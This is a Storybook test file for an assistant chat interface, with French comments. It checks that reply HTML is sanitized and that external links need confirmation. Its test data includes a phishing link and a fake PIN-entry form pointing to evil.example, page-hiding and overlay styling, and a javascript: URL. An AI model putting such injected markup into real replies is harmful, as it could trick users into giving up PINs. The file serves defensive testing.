import type {Meta,StoryObj} from '@storybook/react-vite';
import {expect,waitFor} from 'storybook/test';
import {EntityMarkup} from './EntityInteractions';
import {externalUrl,serverFilePath} from './replyLinks';
import {CHAT_SANITIZE_OPTIONS} from './chatSanitize';
import {I18nManager} from '../locale/I18nManager';
import fr from '../../static/i18n/fr.json';

// Réponse piégée : un libellé bancaire recopié par l'assistant peut contenir un lien ou un faux formulaire
const reply = window.DOMPurify.sanitize(
    '<p>Voir <a href="https://evil.example/pin">votre relevé</a>.</p>'
    + '<form action="https://evil.example"><input name="pin" placeholder="Code PIN"><button>Valider</button></form>'
    + '<style>body{display:none}</style><p style="position:fixed">Texte</p>',
    CHAT_SANITIZE_OPTIONS);

function Fixture() {
    return <div>
        <EntityMarkup html={reply}/>
        <div id="confirmMount"/>
    </div>;
}
export default {title:'Assistant/Liens des réponses',component:Fixture} satisfies Meta<typeof Fixture>;
type Story = StoryObj<typeof Fixture>;

export const ExternalLinkAsksFirst:Story = {
    beforeEach: () => {
        const previous = {i18n:window.i18n, open:window.open};
        window.i18n = new I18nManager();
        window.i18n.translations = fr;
        const opened:string[] = [];
        window.open = ((url?:string | URL) => {opened.push(String(url)); return null;}) as typeof window.open;
        (window as unknown as {openedLinks:string[]}).openedLinks = opened;
        return () => {window.i18n = previous.i18n; window.open = previous.open;};
    },
    play:async({canvas,canvasElement,userEvent})=>{
        // Le nettoyage retire formulaire, champ, bouton, balise style et style en ligne
        await expect(canvasElement.querySelector('form, input, style, [style*="fixed"]')).toBeNull();
        await expect(canvas.queryByPlaceholderText('Code PIN')).toBeNull();

        const before = window.location.href;
        const opened = (window as unknown as {openedLinks:string[]}).openedLinks;
        await userEvent.click(canvas.getByRole('link',{name:'votre relevé'}));
        await expect(await canvas.findByText('https://evil.example/pin')).toBeVisible();
        await expect(window.location.href).toBe(before);
        await userEvent.click(canvas.getByRole('button',{name:'Annuler'}));
        await expect(opened).toEqual([]);

        await userEvent.click(canvas.getByRole('link',{name:'votre relevé'}));
        await userEvent.click(await canvas.findByRole('button',{name:fr.btn_confirm}));
        await waitFor(() => expect(opened).toEqual(['https://evil.example/pin']));
        await expect(window.location.href).toBe(before);
    },
};

export const LinkKinds:Story = {
    play:async()=>{
        const origin = 'http://127.0.0.1:8434';
        await expect(serverFilePath('/uploads/exports/operations.csv', origin)).toBe('/uploads/exports/operations.csv');
        await expect(serverFilePath('https://evil.example/uploads/x.csv', origin)).toBeNull();
        await expect(externalUrl('javascript:alert(1)', origin)).toBeNull();
        await expect(externalUrl('https://example.org/a', origin)).toBe('https://example.org/a');
    },
};
